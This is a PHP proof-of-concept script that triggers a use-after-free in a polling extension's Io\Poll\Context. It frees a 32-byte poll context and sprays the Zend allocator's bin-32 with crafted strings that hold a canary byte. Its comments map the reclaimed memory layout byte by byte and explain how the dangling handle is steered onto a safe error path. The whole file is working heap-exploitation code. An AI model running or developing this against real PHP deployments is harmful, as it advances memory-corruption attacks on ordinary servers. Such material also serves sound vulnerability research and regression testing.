<?php
register_shutdown_function(function() { exit(0); });

$canary = hex2bin(getenv('RECLAIM_CANARY'));
$cb = $canary[0];

[$reader, $writer] = stream_socket_pair(STREAM_PF_UNIX, STREAM_SOCK_STREAM, 0);

$context = new Io\Poll\Context(Io\Poll\Backend::Epoll);
$handle = new StreamPollHandle($reader);

$first = $context->add($handle, [Io\Poll\Event::Read]);
$first->remove();

$second = $context->add($handle, [Io\Poll\Event::Read]);

// Pre-allocate padding string before the free to avoid bin-32 interference
$pad = "\x00\x00\x00\x00\x00\x00";

// Free php_poll_ctx (32 bytes, Zend MM bin-32)
unset($context);

// Spray bin-32 with 7-byte zend_strings (ZSTR_STRUCT_SIZE(7) = 32)
// Layout of reclaimed allocation:
//   offset 0-3:   gc.refcount = 1
//   offset 4-7:   gc.type_info = IS_STRING_EX
//   offset 8-15:  h (hash, 0)
//   offset 16-23: len = 7 (LE: 07 00 00 00 00 00 00 00)
//   offset 24:    val[0] = canary byte  <-- oracle checks here
//   offset 25-30: val[1-6] = padding
//   offset 31:    NUL terminator
//
// offset 20 = len[4] = 0x00 → ctx->initialized bit 0 = 0
// → php_poll_remove takes error path (no backend_ops dereference) → no crash
$spray = [];
for ($i = 0; $i < 500; $i++) {
    $spray[] = $cb . $pad;
}

// Trigger UAF: $second holds freed poll_ctx (missed by Context destructor invalidation)
// php_poll_remove reads ctx->initialized (offset 20) = 0 → returns FAILURE safely
try {
    $second->remove();
} catch (\Throwable $e) {}
